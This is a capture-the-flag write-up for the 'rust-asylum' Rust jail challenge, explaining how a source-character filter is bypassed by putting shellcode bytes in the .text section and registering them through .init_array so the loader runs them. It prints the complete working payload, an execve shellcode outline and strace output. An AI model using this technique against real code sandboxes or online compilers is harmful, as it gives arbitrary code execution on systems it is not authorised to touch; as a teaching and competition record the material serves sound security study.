# rust-asylum — Writeup

**CTF:** jailCTF 2026  
**Category:** Jail / Misc (Rust)  
**Author:** cinabun / @lunbun_  
**Points:** 488 (10 solves)  
**Flag:** `jail{you_escaped_the_rust_asylum_███████████████████}`

---

## TL;DR

You get to write Rust code, but almost every useful character is banned — no `()`, no `{}`, no `!`, no uppercase, no `unsafe`. You can't call functions, open blocks, or use macros. The flag lives behind `/readflag givemetheflag`.

The trick: drop shellcode into the `.text` section, put a pointer to it in `.init_array`, and let the dynamic linker "call" it for you before `main` even runs. No parentheses required.

---

## What's the challenge?

Remote:

```text
nc challs.pyjail.club 21059
```

You get a little Python wrapper (`main.py`) that:

1. Reads one line of "Rust" from you  
2. Filters it hard  
3. Sticks it inside `fn main(){ ... }`  
4. Compiles with `rustc`  
5. Runs the binary  

If it works, your program is supposed to somehow print the flag. The flag is **not** a normal file — it's locked inside a setuid-style helper:

```c
// simplified
// only prints the flag if you run:
//   /readflag givemetheflag
```

So the goal is clear: **execute** `/readflag` with the argument `givemetheflag`.

---

## The walls (aka why this is mean)

Here's the filter, roughly:

```python
banned = "(){}!"
banned += "ABCDEFGHIJKLMNOPQRSTUVWXYZ"

for c in src:
    if ord(c) < 0x20 or ord(c) > 0x7e or c in banned:
        print("no")
        exit(1)

if "unsafe" in src:
    print("that would be too easy")
    exit(1)

# then:  fn main(){ + your code + }
```

What that kills in practice:

| Banned | Why it hurts |
|--------|----------------|
| `()` | No function calls. At all. `foo()` is illegal. Even types like `fn()` need parens. |
| `{}` | No blocks, no `if`/`for`/`match` bodies, no struct literals with fields. You're stuck inside the one `main` the wrapper opened. |
| `!` | No macros. Bye `println!`, `vec!`, `include_str!`, `asm!`, … |
| `A–Z` | Almost every useful std type is PascalCase: `Command`, `String`, `File`, `Process`, … |
| `unsafe` | No raw FFI / pointer games the "normal" way |

Also: stderr of the binary is thrown away, so panicking the flag out (a classic Rust jail trick) wouldn't help here anyway. And the flag isn't sitting in `flag.txt` at runtime — only `/readflag` can reveal it.

At this point a reasonable person thinks: "so I just… can't do anything?"

Almost. Almost.

---

## What *can* you still write?

A surprising amount of boring Rust still typechecks:

```rust
let x = 1;
let s = "hi";
let a = [1, 2, 3];
struct foo;          // unit struct — no braces needed
use std::process;
#[used] static x: u8 = 1;
#[link_section = ".something"] static y: u8 = 1;
```

Attributes with `name = "value"` form are fine (no parens).  
`static mut` is fine.  
Lowercase paths like `std::process::abort` exist as *values* (function items) — but **naming** them does not **call** them:

```rust
std::process::abort;   // compiles, does nothing useful
// std::process::abort();  // would call it — banned parens
```

So we need something that runs code **without us writing a call**.

---

## The "who calls the function for me?" idea

On Linux, ELF binaries have a special list of function pointers called **`.init_array`**.

Before your `main` runs, the dynamic linker walks that list and **calls every pointer** in it. It's how C++ global constructors and various runtime setup work. You don't write `()` — the loader does the call for you.

If we can put "the address of some code we control" into `.init_array`, that code runs at startup.

### Attempt 1: point at a real Rust function

```rust
#[link_section = ".init_array"]
#[used]
static x = std::process::abort;  // type needed...
```

Rust demands a type on statics. The helpful error says: use `fn() -> !` — which contains the banned characters `(` and `)`.

Raw pointers almost work:

```rust
static x: *const u8 = std::process::abort as *const u8;
```

…but normal `static` values must be `Sync`, and raw pointers aren't.  
**`static mut` skips that check.**

```rust
#[link_section = ".init_array"]
#[used]
static mut x: *const u8 = std::process::abort as *const u8;
```

That compiles. Running it **aborts**. So the linker really is calling whatever address we plant. Nice.

We can't define our own Rust function (needs `()` and `{}`), and `abort` doesn't get us a flag. We need **arbitrary code**.

### Attempt 2: plant shellcode

Idea:

1. Put raw machine code bytes in an **executable** section (`.text`)  
2. Point `.init_array` at those bytes  
3. Loader jumps into our shellcode  

```rust
#[link_section = ".text"]
#[used]
static s: [u8; N] = [/* bytes */];

#[link_section = ".init_array"]
#[used]
static mut x: *const u8 = &s as *const u8;
```

No parentheses, no braces, no bang, no uppercase, no `unsafe` keyword.  
All decimal numbers for the bytes so we never need hex letters either.

Sanity check shellcode: print `HELLO\n` and exit — worked locally. Then real payload time.

---

## The shellcode

We need the moral equivalent of:

```c
char *argv[] = { "/readflag", "givemetheflag", NULL };
execve("/readflag", argv, NULL);
```

On x86_64 Linux that's syscall **59** (`execve`):

| Register | Meaning |
|----------|---------|
| `rax` | 59 |
| `rdi` | pointer to path string |
| `rsi` | pointer to argv array |
| `rdx` | envp (we use `NULL`) |

Build the strings and argv on the stack (classic position-independent CTF shellcode), then `syscall`. If it fails, `exit(1)`.

Rough NASM shape:

```asm
xor edx, edx                 ; envp = NULL

; push "givemetheflag\0..."
; mov rcx, rsp

; push "/readflag\0..."
; mov rdi, rsp

; push NULL, rcx, rdi
; mov rsi, rsp               ; argv

push 59
pop rax
syscall
```

`strace` confirmed the right call:

```text
execve("/readflag", ["/readflag", "givemetheflag"], NULL)
```

---

## Final payload

One line, filter-clean:

```text
#[link_section=".text"]#[used]static s:[u8;68]=[49,210,72,184,101,102,108,97,103,0,0,0,80,72,184,103,105,118,101,109,101,116,104,80,72,137,225,184,103,0,0,0,80,72,184,47,114,101,97,100,102,108,97,80,72,137,231,49,192,80,81,87,72,137,230,106,59,88,15,5,106,60,88,106,1,95,15,5];#[link_section=".init_array"]#[used]static mut x:*const u8=&s as *const u8;
```

What the wrapper actually compiles:

```rust
fn main(){
  #[link_section=".text"]
  #[used]
  static s: [u8; 68] = [ ...shellcode... ];

  #[link_section=".init_array"]
  #[used]
  static mut x: *const u8 = &s as *const u8;
}
```

`main` is empty of useful work. It doesn't matter — **by the time `main` starts, the flag is already printed** (or the process has been replaced by `/readflag`).

Remote:

```text
> <payload>
jail{you_escaped_the_rust_asylum_███████████████████}
```

---

## Why each piece matters (cheat sheet)

| Piece | Role |
|-------|------|
| `#[link_section=".text"]` | Put bytes where the CPU is allowed to execute them |
| `#[used]` | Don't let rustc/linker "optimize away" our statics |
| `static s: [u8; N] = [...]` | The shellcode itself (no calls, no macros) |
| `#[link_section=".init_array"]` | Register a constructor pointer |
| `static mut` | Bypass `Sync` requirement on raw pointers |
| `*const u8` | "Function pointer" type that doesn't need `fn()` syntax |
| `&s as *const u8` | Address of shellcode, no call syntax |
| Loader | The actual "call" we aren't allowed to write |

---

## Failed / dead paths (so you don't re-suffer)

- **`Command` / `std::process::…()`** — uppercase + parentheses  
- **`println!` / `include_str!` / `asm!`** — `!` banned  
- **Close `main` early and add free items** — `}` banned  
- **`panic_any(flag)`** — classic other Rust jails; here flag isn't a readable file, and stderr is discarded  
- **Unicode lookalike parens/braces** — filter only allows ASCII `0x20–0x7e`  
- **`.init_array` with `usize = fn as usize`** — const eval forbids pointer→int  
- **Custom section without a leading `.` (e.g. `text`)** — ends up non-executable → SIGSEGV  

---

## Local test tip

If you don't have `/readflag` on your box, `bwrap` (bubblewrap) is enough:

```bash
bwrap --ro-bind /usr /usr --ro-bind /lib /lib --ro-bind /lib64 /lib64 \
  --ro-bind ./fake_readflag /readflag \
  --ro-bind ./jail /jail /jail
```

Or trust `strace -e execve` on a tiny mmap+jump loader for the shellcode alone.

---

## Takeaways

1. **Character filters on source ≠ filters on machine code.** If you can emit bytes and get them executed, the language front-end is just an obstacle course.  
2. **Runtime and linker features are part of the attack surface** — `.init_array` is a free function-call primitive.  
3. **Type-system side doors matter** — `static mut` + a "dumb" pointer type dodged both `Sync` and the forbidden `fn()` spelling.  
4. Rust jails that ban `unsafe` are not automatically safe if you can still control section layout and raw bytes.

---

## Exploit script

See `solve.py` in this directory — connects, sends the one-liner, prints the flag.

---

*Solved by parking shellcode in `.text` and getting the dynamic linker to call it via `.init_array`, because writing `()` would have been too mainstream.*
